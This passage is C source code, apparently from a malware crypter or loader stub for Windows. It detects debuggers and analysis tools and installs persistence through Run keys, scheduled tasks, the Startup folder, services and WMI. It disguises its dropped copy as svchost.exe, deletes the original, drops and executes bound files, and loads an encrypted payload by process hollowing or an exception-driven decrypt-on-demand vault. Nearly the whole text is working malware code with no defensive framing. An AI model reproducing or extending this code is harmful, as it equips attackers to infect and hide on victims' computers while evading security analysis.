    if(s==(HANDLE)(uptr)-1) return 0;
    *(uint32_t*)pe=sizeof(pe);
    int match=0;
    if(A(Process32First)(s,pe)){
        do{
            if(*(uint32_t*)(pe+8)==parent){
                const char* nm=(const char*)(pe+(OS64?0x2C:0x24));
                const char* bad[]={"windbg.exe","x64dbg.exe","ollydbg.exe","ida.exe","ida64.exe",
                    "procmon.exe","procexp.exe","python.exe","pythonw.exe","powershell.exe",NULL};
                for(int i=0;bad[i];i++) if(xstrcmpi(nm,bad[i])==0){ match=1; break; }
                break;
            }
        }while(A(Process32Next)(s,pe));
    }
    A(CloseHandle)(s);
    return match;
}
static int is_analysis(void){
    int score=0;
    if(aa_sleep_skip()) score+=2;
    if(aa_interaction()) score+=1;
    if(aa_parent()) score+=3;
    return score>=2;
}
static void wipe_and_exit(void);
static void do_delay(void){
    uint32_t t1=A(GetTickCount)(); A(Sleep)(1200);
    if(A(GetTickCount)()-t1 < 900) wipe_and_exit();
    volatile uint32_t z=0; for(uint32_t i=0;i<200000;i++) z+=(i^(z>>1));
}

/* =============================================================
 * Persistence, binder, mitigation, mutex
 * ============================================================= */
static void str_replace(const char* in, const char* tok, const char* rep, char* out, size_t cap){
    size_t o=0, tl=xstrlen(tok), rl=xstrlen(rep);
    for(const char* p=in; *p && o+rl<cap; ){
        if(xstrncmp(p,tok,tl)==0){ xmemcpy(out+o,rep,rl); o+=rl; p+=tl; }
        else out[o++]=(char)*p++;
    }
    out[o]=0;
}
static void run_hidden(const char* cmd){
    uptr si[18], pi[8]; xmemset(si,0,sizeof(si)); xmemset(pi,0,sizeof(pi));
    *(uint32_t*)si=OS64?104:68;                       /* sizeof(STARTUPINFOA) */
    *(uint32_t*)((unsigned char*)si+(OS64?60:44))=1;  /* STARTF_USESHOWWINDOW */
    *(uint16_t*)((unsigned char*)si+(OS64?64:48))=0;  /* SW_HIDE */
    A(CreateProcessA)(0,(char*)cmd,0,0,0,0x08000000 /* CREATE_NO_WINDOW */,0,0,si,pi);
}
static void do_persistence(char* selfPath){
    char app[MAX_PATH]; uint32_t n=A(GetEnvironmentVariableA)("APPDATA",app,MAX_PATH);
    if(!n || n>=MAX_PATH) return;
    char drop[MAX_PATH];
    if(g_custom_mask & 1){
        char custom[512]; deobf(OSTr(drop),custom);
        str_replace(custom,"%APPDATA%",app,drop,sizeof(drop));
    } else {
        /* %APPDATA%\Microsoft\Windows\svchost.exe */
        A(CreateDirectoryA)(app,0);
        xstrcmpi(app,app);
        char dir[MAX_PATH];
        /* build %APPDATA%\Microsoft\Windows */
        size_t l=xstrlen(app);
        xmemcpy(dir,app,l);
        const char* sub="\\Microsoft\\Windows";
        xmemcpy(dir+l,sub,xstrlen(sub)+1);
        A(CreateDirectoryA)(dir,0);
        xmemcpy(drop,dir,xstrlen(dir));
        const char* fn="\\svchost.exe";
        xmemcpy(drop+xstrlen(dir),fn,xstrlen(fn)+1);
    }
    /* ensure custom drop directory exists (prefix-by-prefix) */
    if(g_custom_mask & 1){
        for(char* q=drop+3; *q; q++){
            if(*q=='\\'){ char save=*q; *q=0; A(CreateDirectoryA)(drop,0); *q=save; }
        }
    }
    if(xstrcmpi(selfPath,drop)!=0){
        A(CopyFileA)(selfPath,drop,0);
        A(SetFileAttributesA)(drop,0x01|0x04); /* HIDDEN|SYSTEM */
    }
    char val[512]; deobf(OSTr(runval),val);
    /* 1: HKCU Run */
    if(g_persist_mask & 1){
        HANDLE h=NULL;
        if(A(RegOpenKeyExA)((HANDLE)(uptr)0x80000001,
            "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, 0x20006, &h)==0){
            A(RegSetValueExA)(h,val,0,1,(const unsigned char*)drop,(uint32_t)xstrlen(drop)+1);
            A(RegCloseKey)(h);
        }
    }
    /* 2: schtasks */
    if(g_persist_mask & 2){
        char tname[256], cmd[1200];
        deobf(OSTr(task),tname);
        const char* a="schtasks /create /tn \"";
        const char* b="\" /tr \"";
        const char* c="\" /sc onlogon /rl LIMITED /f >nul 2>&1";
        size_t p=0;
        xmemcpy(cmd+p,a,xstrlen(a)); p+=xstrlen(a);
        xmemcpy(cmd+p,tname,xstrlen(tname)); p+=xstrlen(tname);
        xmemcpy(cmd+p,b,xstrlen(b)); p+=xstrlen(b);
        xmemcpy(cmd+p,drop,xstrlen(drop)); p+=xstrlen(drop);
        xmemcpy(cmd+p,c,xstrlen(c)+1);
        run_hidden(cmd);
    }
    /* 3: Startup folder */
    if(g_persist_mask & 4){
        char st[MAX_PATH];
        size_t l=xstrlen(app); xmemcpy(st,app,l);
        const char* s="\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\";
        xmemcpy(st+l,s,xstrlen(s)+1);
        xmemcpy(st+xstrlen(st),val,xstrlen(val)+1);
        if(xstrcmpi(selfPath,st)!=0) A(CopyFileA)(drop,st,0);
    }
    /* 4: service (sc create / start) */
    if(g_persist_mask & 8){
        char cmd[1200];
        const char* a="sc create "; const char* b=" binPath= \""; const char* c="\" start= auto >nul 2>&1";
        size_t p=0;
        xmemcpy(cmd+p,a,xstrlen(a)); p+=xstrlen(a);
        xmemcpy(cmd+p,val,xstrlen(val)); p+=xstrlen(val);
        xmemcpy(cmd+p,b,xstrlen(b)); p+=xstrlen(b);
        xmemcpy(cmd+p,drop,xstrlen(drop)); p+=xstrlen(drop);
        xmemcpy(cmd+p,c,xstrlen(c)+1);
        run_hidden(cmd);
    }
    /* 5: WMI event subscription */
    if(g_persist_mask & 16){
        char tmpl[1024], cmd[1600];
        deobf(OSTr(wmi),tmpl);
        str_replace(tmpl,"%s",drop,cmd,sizeof(cmd));
        run_hidden(cmd);
    }
#if CFG_MELT
    if(xstrcmpi(selfPath,drop)!=0){
        char cmd[1200];
        const char* a="cmd /C ping 127.0.0.1 -n 3 >nul & del /f /q \"";
        const char* b="\" >nul 2>&1";
        size_t p=0;
        xmemcpy(cmd+p,a,xstrlen(a)); p+=xstrlen(a);
        xmemcpy(cmd+p,selfPath,xstrlen(selfPath)); p+=xstrlen(selfPath);
        xmemcpy(cmd+p,b,xstrlen(b)+1);
        run_hidden(cmd);
    }
#endif
}

static void do_binder(void){
#if CFG_BINDER
    char tmp[MAX_PATH];
    uint32_t n=A(GetEnvironmentVariableA)("TEMP",tmp,MAX_PATH);
    if(!n || n>=MAX_PATH) return;
    for(uint32_t i=0;i<__BIND_COUNT__;i++){
        const BoundFile* bf=&g_binds[i];
        char path[MAX_PATH];
        size_t l=xstrlen(tmp);
        xmemcpy(path,tmp,l);
        path[l]='\\';
        xmemcpy(path+l+1,bf->name,bf->name_len+1);
        HANDLE h=A(CreateFileA)(path,0x40000000,0,0,2 /* CREATE_ALWAYS */,0x80,0);
        if(h!=(HANDLE)(uptr)-1){
            unsigned char* content=(unsigned char*)A(VirtualAlloc)(0,bf->size+16,0x3000,0x04);
            if(content){
                xmemcpy(content,bf->data,bf->size);
#if CFG_ENCRYPTION
                chacha20_xor_at(content,bf->size,0,1000u+(uint32_t)(bf-g_binds)*10000000u);
#endif
                uint32_t w=0;
                A(WriteFile)(h,content,bf->size,&w,0);
                wipe(content,bf->size+16);
                A(VirtualFree)(content,0,0x8000);
            }
            A(CloseHandle)(h);
            if(bf->exec){
                char cmd[1200];
                const char* q="\"";
                size_t p=0;
                xmemcpy(cmd+p,q,1); p+=1;
                xmemcpy(cmd+p,path,xstrlen(path)); p+=xstrlen(path);
                xmemcpy(cmd+p,q,2); /* quote + NUL */
                uptr pi[8]; xmemset(pi,0,sizeof(pi));
                A(CreateProcessA)(0,cmd,0,0,0,0x08000000,0,0,0,pi);
            }
        }
    }
#endif
}

static void do_hardening(void){
#if CFG_BLOCK_DLL
    /* ProcessSignaturePolicy=8: MicrosoftSignedOnly=1 blocks unsigned DLL injection */
    unsigned char pol[8]; xmemset(pol,0,sizeof(pol));
    *(uint32_t*)pol=1;
    A(SetProcessMitigationPolicy)(8,pol,sizeof(pol));
#endif
#if CFG_MUTEX
    char mtx[256]; deobf(OSTr(mutex),mtx);
    A(CreateMutexA)(0,0,mtx);
    if(A(GetLastError)()==183 /* ERROR_ALREADY_EXISTS */) wipe_and_exit();
#endif
}

/* =============================================================
 * PE loader (in-process / hollowing) + VEH page vault
 * ============================================================= */
typedef struct { uint32_t rva, vsz, rsz, roff, chr; } SecInfo;

static uint32_t sec_prot(uint32_t chr){
    int e=(chr&0x20000000)!=0, r=(chr&0x40000000)!=0, w=(chr&0x80000000)!=0;
    if(e&&w) return 0x40;      /* PAGE_EXECUTE_READWRITE */
    if(e&&r) return 0x20;      /* PAGE_EXECUTE_READ */
    if(e)    return 0x10;      /* PAGE_EXECUTE */
    if(w)    return 0x04;      /* PAGE_READWRITE */
    if(r)    return 0x02;      /* PAGE_READONLY */
    return 0x01;               /* PAGE_NOACCESS */
}

static int apply_relocs(unsigned char* base, size_t img_sz, uint32_t dd_off, uint32_t nsec, uint32_t sec_off, uptr delta){
    if(!delta) return 1;
    /* read reloc dir from mapped headers (may be wiped, so we use embedded info) */
    const unsigned char* src=g_payload; /* before wipe; caller passes copy in memory */
    (void)src; (void)img_sz;
    /* reloc directory passed via g_reloc_rva/g_reloc_sz globals set by loader */
    extern uint32_t g_reloc_rva, g_reloc_sz;
    if(!g_reloc_rva || !g_reloc_sz || g_reloc_rva>=img_sz) return 1;
    unsigned char* p=base+g_reloc_rva;
    size_t done=0;
    while(done<g_reloc_sz){
        uint32_t vrva=*(uint32_t*)p, blk=*(uint32_t*)(p+4);
        if(blk<8) break;
        uint32_t cnt=(blk-8)/2;
        uint16_t* e=(uint16_t*)(p+8);
        for(uint32_t i=0;i<cnt;i++){
            uint16_t t=e[i]>>12, off=e[i]&0xFFF;
            uptr where=(uptr)(base+vrva+off);
            if(t==10 /* DIR64 */ && OS64) *(uint64_t*)where+=delta;
            else if(t==3 /* HIGHLOW */ && !OS64) *(uint32_t*)where+=(uint32_t)delta;
        }
        done+=blk; p+=blk;
    }
    (void)dd_off; (void)nsec; (void)sec_off;
    return 1;
}

static int resolve_imports(unsigned char* base, size_t img_sz){
    extern uint32_t g_imp_rva, g_imp_sz;
    if(!g_imp_rva || !g_imp_sz || g_imp_rva>=img_sz) return 1;
    unsigned char* imp=base+g_imp_rva;
    while(*(uint32_t*)imp){
        /* IMAGE_IMPORT_DESCRIPTOR: OriginalFirstThunk(0), TimeDateStamp(4),
         * ForwarderChain(8), Name(12), FirstThunk(16) */
        uint32_t oft=*(uint32_t*)(imp+0), name=*(uint32_t*)(imp+12), ft=*(uint32_t*)(imp+16);
        if(!name || name>=img_sz) break;
        HANDLE mod=(HANDLE)A(LoadLibraryA)((const char*)(base+name));
        if(!mod) return 0;
        uptr* o=(uptr*)(base+(oft?oft:ft));
        uptr* f=(uptr*)(base+ft);
        for(; *o; o++,f++){
            FARPROC fn=0;
            if(OS64 ? (*o & (1ULL<<63)) : (*o & (1U<<31))){
                uint32_t ord=(uint32_t)(*o & 0xFFFF);
                fn=(FARPROC)A(GetProcAddress)((HANDLE)mod,(const char*)(uptr)ord);
            } else {
                uint16_t hint=0;
                const char* nm=(const char*)(base + (*o & 0x7FFFFFFF) + 2);
                fn=(FARPROC)A(GetProcAddress)((HANDLE)mod,nm);
            }
            if(!fn) return 0;
            *f=(uptr)fn;
        }
        imp+=20;
    }
    return 1;
}

uint32_t g_reloc_rva=0, g_reloc_sz=0, g_imp_rva=0, g_imp_sz=0;
static unsigned char* g_vault_img=NULL;
static size_t g_vault_img_sz=0;
static uint32_t g_vault_page_cnt=0;

/* VEH handler: decrypt one 4KB page on demand using ChaCha20 counter=1+64*page */
#if CFG_VEH_VAULT
static unsigned char g_vault_done[16384];
static uint32_t g_vault_prot[16384];
static long __attribute__((stdcall)) vault_veh(void* info){
    void* er=*(void**)info;                      /* EXCEPTION_POINTERS.ExceptionRecord */
    if(*(uint32_t*)er!=0xC0000005u) return 0;    /* EXCEPTION_ACCESS_VIOLATION */
#if OS64
    /* EXCEPTION_RECORD: Code(0),Flags(4),Record(8),Address(16),NumParams(24),Info[1](40) */
    uptr addr=(uptr)(*(uint64_t*)((unsigned char*)er+40));
#else
    /* EXCEPTION_RECORD x86: Code(0),Flags(4),Record(8),Address(12),NumParams(16),Info[1](24) */
    uptr addr=(uint32_t)(*(uint32_t*)((unsigned char*)er+24));
#endif
    if(addr<(uptr)g_vault_img || addr>=(uptr)(g_vault_img+g_vault_img_sz)) return 0;
    size_t page=(size_t)(addr-(uptr)g_vault_img)/4096;
    if(page>=16384) return 0;
    size_t off=page*4096, len=4096;
    if(off+len>g_vault_img_sz) len=g_vault_img_sz-off;
    uint32_t old=0;
    if(!g_vault_done[page]){
        static unsigned char tmp[4096];
        xmemcpy(tmp,g_vault_img+off,len);
        chacha20_xor_at(tmp,len,off,1u + (uint32_t)(page*64));
        A(VirtualProtect)(g_vault_img+off,len,0x04,&old); /* RW while patching decrypted bytes */
        xmemcpy(g_vault_img+off,tmp,len);
        wipe(tmp,sizeof(tmp));
        g_vault_done[page]=1;
    }
    uint32_t prot=g_vault_prot[page]?g_vault_prot[page]:0x20;
#if OS64
    uint32_t wtype=(uint32_t)(*(uint64_t*)((unsigned char*)er+32)); /* Info[0]: 0=read,1=write */
#else
    uint32_t wtype=(uint32_t)(*(uint32_t*)((unsigned char*)er+16));
#endif
    if(wtype==1) prot=0x04; /* write fault: grant RW so instruction can complete */
    A(VirtualProtect)(g_vault_img+off,len,prot,&old);
    return -1; /* EXCEPTION_CONTINUE_EXECUTION */
}
#endif

static void load_and_run(unsigned char* pe, size_t len, int hollow){
    uint32_t peoff=*(uint32_t*)(pe+0x3C);
    uint16_t magic=*(uint16_t*)(pe+peoff+24);
    if(magic!=(OS64?0x20B:0x10B)) wipe_and_exit();
    uint32_t dd_off=(OS64?peoff+24+112:peoff+24+96);
    uint32_t nsec=*(uint16_t*)(pe+peoff+6);
    uint32_t optsz=*(uint16_t*)(pe+peoff+20);
    uint32_t secoff=peoff+24+optsz;
    uint32_t oep=*(uint32_t*)(pe+peoff+24+16);
    uptr imgbase=OS64 ? *(uint64_t*)(pe+peoff+24+24) : *(uint32_t*)(pe+peoff+24+28);
    uint32_t imgsz=*(uint32_t*)(pe+peoff+24+56);
    uint32_t hdrsz=*(uint32_t*)(pe+peoff+24+60);
    g_reloc_rva=*(uint32_t*)(pe+dd_off+5*8);
    g_reloc_sz =*(uint32_t*)(pe+dd_off+5*8+4);
    g_imp_rva  =*(uint32_t*)(pe+dd_off+1*8);
    g_imp_sz   =*(uint32_t*)(pe+dd_off+1*8+4);
    uint32_t tls_rva=*(uint32_t*)(pe+dd_off+9*8);
    uint32_t tls_sz =*(uint32_t*)(pe+dd_off+9*8+4);
    if(imgsz<len || imgsz>0x40000000 || hdrsz>imgsz) wipe_and_exit();

    /* Step 1: map + relocate + resolve imports locally in our process */
    unsigned char* local=(unsigned char*)A(VirtualAlloc)(0,imgsz,0x3000,0x04);
    if(!local) wipe_and_exit();
    xmemset(local,0,imgsz);
    xmemcpy(local,pe,hdrsz);
    for(uint32_t i=0;i<nsec;i++){
        unsigned char* sc=pe+secoff+i*40;
        uint32_t vsz=*(uint32_t*)(sc+8), va=*(uint32_t*)(sc+12);
        uint32_t rsz=*(uint32_t*)(sc+16), roff=*(uint32_t*)(sc+20);
        if(rsz && roff+rsz<=len && va+rsz<=imgsz) xmemcpy(local+va,pe+roff,rsz);
        (void)vsz;
    }
    uptr delta=(uptr)local-(uptr)imgbase;
    apply_relocs(local,imgsz,dd_off,nsec,secoff,delta);
    if(!resolve_imports(local,imgsz)) wipe_and_exit();

    if(hollow){
        /* Step 2: create suspended host, unmap, write fixed image, set context, resume */
        char host[512]; deobf(OSTr(host),host);
        uptr si[18], pi[8]; xmemset(si,0,sizeof(si)); xmemset(pi,0,sizeof(pi));
        *(uint32_t*)si=OS64?104:68;
        if(!A(CreateProcessA)(0,host,0,0,0,4 /* CREATE_SUSPENDED */,0,0,si,pi)) wipe_and_exit();
        HANDLE hp=(HANDLE)pi[0], ht=(HANDLE)pi[2];
        /* unmap host image at its preferred base if present */
        NtCall(SYS_NtUnmapViewOfSection,(uptr)hp,(uptr)imgbase,0,0,0,0);
        uptr target=(uptr)imgbase; uptr rsz=imgsz;
        int st=NtCall(SYS_NtAllocateVirtualMemory,(uptr)hp,(uptr)&target,0,(uptr)&rsz,0x3000,0x40);
        if((st<0 && st!=-1) || !target) wipe_and_exit();
        if(target!=(uptr)imgbase){
            /* rebase fixed local image to new target */
            apply_relocs(local,imgsz,dd_off,nsec,secoff,target-(uptr)local);
        }
        *(uptr*)(local+peoff+24+(OS64?24:28))=target; /* keep headers consistent with new base */
        NtCall(SYS_NtWriteVirtualMemory,(uptr)hp,target,(uptr)local,imgsz,0,0);
        unsigned char ctx[1232]; xmemset(ctx,0,sizeof(ctx));
        *(uint32_t*)ctx=(OS64?0x00100000:0x00000020); /* CONTEXT_FULL */
#if OS64
        *(uptr*)(ctx+0xF8)=target+oep; /* Rip */
#else
        *(uint32_t*)(ctx+0xB8)=(uint32_t)(target+oep); /* Eip */
#endif
        NtCall(SYS_NtSetContextThread,(uptr)ht,(uptr)ctx,0,0,0,0);
        NtCall(SYS_NtResumeThread,(uptr)ht,0,0,0,0,0);
        A(CloseHandle)(ht); A(CloseHandle)(hp);
        wipe(local,imgsz);
        A(VirtualFree)(local,0,0x8000);
        wipe_and_exit();
    }

#if CFG_VEH_VAULT
    /* Step 2 (vault): re-encrypt local image with ChaCha20 (counter=1+64*page), lock NOACCESS, VEH decrypts on demand */
    for(uint32_t pg=0; pg<(imgsz+4095)/4096; pg++){
        size_t off=pg*4096, ln=(off+4096>imgsz)?(imgsz-off):4096;
        chacha20_xor_at(local+off,ln,off,1u+pg*64);
    }
    g_vault_img=local; g_vault_img_sz=imgsz;
    xmemset(g_vault_done,0,sizeof(g_vault_done));
    xmemset(g_vault_prot,0,sizeof(g_vault_prot));
    for(uint32_t i=0;i<nsec;i++){
        unsigned char* sc=pe+secoff+i*40;
        uint32_t vsz=*(uint32_t*)(sc+8), va=*(uint32_t*)(sc+12);
        uint32_t pr=sec_prot(*(uint32_t*)(sc+36));
        if(!vsz) continue;
        for(uint32_t pg=va/4096; pg<(va+vsz+4095)/4096 && pg<16384; pg++)
            g_vault_prot[pg]=pr;
    }
    A(AddVectoredExceptionHandler)(1,(void*)vault_veh);
    uint32_t old=0;
    A(VirtualProtect)(local,imgsz,0x01,&old); /* PAGE_NOACCESS */
    volatile unsigned char touch=*(volatile unsigned char*)(local+oep);
    (void)touch;
#else
    for(uint32_t i=0;i<nsec;i++){
        unsigned char* sc=pe+secoff+i*40;
        uint32_t vsz=*(uint32_t*)(sc+8), va=*(uint32_t*)(sc+12), rsz=*(uint32_t*)(sc+16);
        uint32_t old=0;
        A(VirtualProtect)(local+va,vsz?vsz:rsz,sec_prot(*(uint32_t*)(sc+36)),&old);
    }
#endif
    A(FlushInstructionCache)((HANDLE)(uptr)-1,local,imgsz);

#if CFG_ANTI_DUMP
    xmemset(local,0,hdrsz<0x400?hdrsz:0x400);
#endif
    /* TLS callbacks */
    if(tls_sz && tls_rva && tls_rva<imgsz){
        uptr* cbs=(uptr*)(*(uptr*)(local+tls_rva+(OS64?24:12)));
        if(cbs){
            for(; *cbs; cbs++){
                void (WINAPI *cb)(void*,uint32_t,void*)=(void(WINAPI*)(void*,uint32_t,void*))(*cbs+delta);
                cb(local,1,0);
            }
        }
    }
    ((void (WINAPI*)(void))(local+oep))();
}

/* =============================================================
 * Main flow + entry points
 * ============================================================= */
static void wipe_and_exit(void){
    wipe((unsigned char*)g_payload, g_payload_len);
    A(ExitProcess)(0);
    for(;;){}
}

static void stub_main(void){
    __POLY_CALL__
    resolve_apis();
    init_syscalls();
    if(!A(ExitProcess)) for(;;){}
    char self[260]; A(GetModuleFileNameA)(0,self,260);

#if CFG_DELAY
    do_delay();
#endif
    do_hardening();

#if CFG_ANTI_DEBUG
    if(is_debugger()) wipe_and_exit();
#endif
#if CFG_ANTI_VM
    if(is_vm()) wipe_and_exit();
#endif
#if CFG_ANTI_ANALYSIS
    if(is_analysis()) wipe_and_exit();
#endif
#if CFG_PERSISTENCE
    do_persistence(self);
#endif
#if CFG_BINDER
    do_binder();
#endif

    unsigned char* buf=(unsigned char*)A(VirtualAlloc)(0,g_payload_raw_len?g_payload_raw_len:g_payload_len+16,0x3000,0x04);
    if(!buf) wipe_and_exit();
    xmemcpy(buf,g_payload,g_payload_len);
#if CFG_ENCRYPTION
    chacha20_xor_at(buf,g_payload_len,0,1);
#endif
    unsigned char* payload=buf;
    size_t plen=g_payload_len;
#if CFG_COMPRESSION
    unsigned char* raw=(unsigned char*)A(VirtualAlloc)(0,g_payload_raw_len,0x3000,0x04);
    if(!raw) wipe_and_exit();
    if(lzss_decompress(buf,g_payload_len,raw,g_payload_raw_len)!=0) wipe_and_exit();
    A(VirtualFree)(buf,0,0x8000);
    wipe(buf,g_payload_len);
    payload=raw; plen=g_payload_raw_len;
#endif
    if(plen<2 || payload[0]!='M' || payload[1]!='Z') wipe_and_exit();
    load_and_run(payload,plen,CFG_HOST_MODE==1);
    wipe(payload,plen);
    A(ExitProcess)(0);
}

/* no-CRT entry (linked with -nostdlib -Wl,-e,EntryPoint) */
#if CFG_HOST_MODE != 2 && CFG_HOST_MODE != 3
__attribute__((noreturn)) void EntryPoint(void){
    stub_main();
    for(;;){}
}
#elif CFG_HOST_MODE == 2
/* DLL mode */
typedef uint32_t (WINAPI *pDllEntry)(void*,uint32_t,void*);
__attribute__((stdcall)) int DllEntry(void* h, uint32_t reason, void* res){
    (void)h; (void)res;
    if(reason==1) stub_main();
    return 1;
}
#else
/* PIC shellcode mode: call/pop base, encrypted blob follows immediately after this code */
__attribute__((noreturn)) void PicStart(void){
    uptr ip;
#if OS64
    __asm__ __volatile__("call 1f\n\t1: pop %0" : "=r"(ip));
#else
    __asm__ __volatile__("call 1f\n\t1: pop %0" : "=r"(ip));
#endif
    /* builder patches __BLOB_GAP__ to exact byte distance from ip to blob start */
    const unsigned char* blob=(const unsigned char*)(ip + __BLOB_GAP__);
    (void)blob;
    stub_main();
    for(;;){}
}
#endif


